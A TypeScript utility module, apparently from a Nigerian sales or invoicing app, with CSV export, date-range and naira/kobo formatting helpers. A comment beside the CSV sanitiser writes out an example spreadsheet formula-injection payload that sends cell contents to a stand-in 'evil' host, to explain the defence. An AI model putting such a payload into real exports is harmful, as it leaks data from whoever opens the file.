import { type RecordRange } from './types'

export function normalizeLogoUrl(value: string | null | undefined) {
  if (!value) return ''
  return value.replace('/storage/v1/object/business-logos/', '/storage/v1/object/public/business-logos/')
}

export function recordDates(range: RecordRange, from: string, to: string) {
  if (range === 'all') return { from: '', to: '' }
  if (range === 'custom') return { from, to }
  const end = new Date()
  const start = new Date(end)
  if (range === 'today') start.setHours(0, 0, 0, 0)
  if (range === 'week') start.setDate(end.getDate() - 6)
  if (range === 'month') start.setDate(end.getDate() - 29)
  if (range === 'year') start.setDate(end.getDate() - 364)
  return { from: start.toISOString().slice(0, 10), to: end.toISOString().slice(0, 10) }
}

// Spreadsheet programs treat a cell that starts with = + - @ (or a tab/return) as a FORMULA, even inside quotes. A product
// or customer named =HYPERLINK("http://evil/"&A1,"x") would then run on whoever opens the export. Text that could start
// a formula gets a leading apostrophe; plain numbers and phone-number-like text are left exactly as they are.
export function csvSafe(value: string | number): string {
  if (typeof value === 'number') return String(value)
  const text = String(value)
  if (/^[+-]?[0-9][0-9 ().,-]*$/.test(text)) return text
  return /^[=+\-@\t\r]/.test(text) ? `'${text}` : text
}

export function csvText(headers: string[], rows: (string | number)[][]): string {
  const escape = (value: string | number) => `"${csvSafe(value).replace(/"/g, '""')}"`
  return [headers, ...rows].map((row) => row.map(escape).join(',')).join('\r\n')
}

export function downloadCsv(filename: string, headers: string[], rows: (string | number)[][]) {
  // The byte-order mark makes Excel read the file as UTF-8, so names with accents and the naira sign display properly.
  const csv = '\ufeff' + csvText(headers, rows)
  const link = document.createElement('a')
  link.href = URL.createObjectURL(new Blob([csv], { type: 'text/csv;charset=utf-8' }))
  link.download = filename
  link.click()
  URL.revokeObjectURL(link.href)
}

const numberWords = [
  'Zero',
  'One',
  'Two',
  'Three',
  'Four',
  'Five',
  'Six',
  'Seven',
  'Eight',
  'Nine',
  'Ten',
  'Eleven',
  'Twelve',
  'Thirteen',
  'Fourteen',
  'Fifteen',
  'Sixteen',
  'Seventeen',
  'Eighteen',
  'Nineteen',
]

const tensWords = ['', '', 'Twenty', 'Thirty', 'Forty', 'Fifty', 'Sixty', 'Seventy', 'Eighty', 'Ninety']

function wordsUnderThousand(value: number): string {
  if (value < 20) return numberWords[value]
  if (value < 100)
    return `${tensWords[Math.floor(value / 10)]}${value % 10 ? `-${numberWords[value % 10].toLowerCase()}` : ''}`
  return `${numberWords[Math.floor(value / 100)]} Hundred${value % 100 ? ` and ${wordsUnderThousand(value % 100)}` : ''}`
}

export function amountInWords(value: number) {
  // Round the input to 2dp first: without this a 3-decimal value can make kobo round to 100
  // with nowhere to carry (e.g. amountInWords(1.005) used to return "One Naira Only").
  const rounded = Math.round(value * 100) / 100
  const whole = Math.floor(Math.abs(rounded))
  const kobo = Math.round((Math.abs(rounded) - whole) * 100)
  if (whole === 0 && kobo === 0) return 'Zero Naira Only'
  const groups = [
    { value: 1_000_000_000, label: 'Billion' },
    { value: 1_000_000, label: 'Million' },
    { value: 1_000, label: 'Thousand' },
  ]
  let remaining = whole
  const parts: string[] = []
  groups.forEach((group) => {
    if (remaining >= group.value) {
      const count = Math.floor(remaining / group.value)
      parts.push(`${wordsUnderThousand(count)} ${group.label}`)
      remaining %= group.value
    }
  })
  if (remaining) parts.push(wordsUnderThousand(remaining))
  return `${parts.join(' ')} Naira${kobo ? ` and ${wordsUnderThousand(kobo)} Kobo` : ''} Only`
}

export function paymentMethodLabel(value: string | null | undefined) {
  const text = String(value ?? '')
    .replace(/_/g, ' ')
    .trim()
  return text ? text.charAt(0).toUpperCase() + text.slice(1) : '—'
}

// Money display. Whole naira stay clean (₦1,200); kobo show only when present (₦1,200.50).
export function formatNaira(value: number | string | null | undefined) {
  const amount = Number(value ?? 0)
  const hasKobo = Math.round(Math.abs(amount) * 100) % 100 !== 0
  return `${amount < 0 ? '-' : ''}₦${Math.abs(amount).toLocaleString('en-NG', { minimumFractionDigits: hasKobo ? 2 : 0, maximumFractionDigits: 2 })}`
}

// Short form used only when the full figure cannot fit its box (₦48.2M). The full figure stays in the tooltip.
export function compactNumber(value: number) {
  const abs = Math.abs(value)
  const units: [number, string][] = [
    [1e12, 'T'],
    [1e9, 'B'],
    [1e6, 'M'],
    [1e3, 'K'],
  ]
  const unit = units.find(([size]) => abs >= size)
  if (!unit) return value.toLocaleString('en-NG', { maximumFractionDigits: 2 })
  return `${(value / unit[0]).toLocaleString('en-NG', { maximumFractionDigits: 2 })}${unit[1]}`
}
export function compactNaira(value: number | string | null | undefined) {
  const amount = Number(value ?? 0)
  return `${amount < 0 ? '-' : ''}₦${compactNumber(Math.abs(amount))}`
}

/** Kobo (what the database stores) as Naira text, e.g. 150050 becomes ₦1,500.50. */
export function formatKobo(kobo: number | string | null | undefined) {
  return formatNaira(Number(kobo ?? 0) / 100)
}

/** Short Naira for chart labels, from kobo: ₦48.2K, ₦1.2M. */
export function compactKobo(kobo: number | string | null | undefined) {
  return compactNaira(Number(kobo ?? 0) / 100)
}
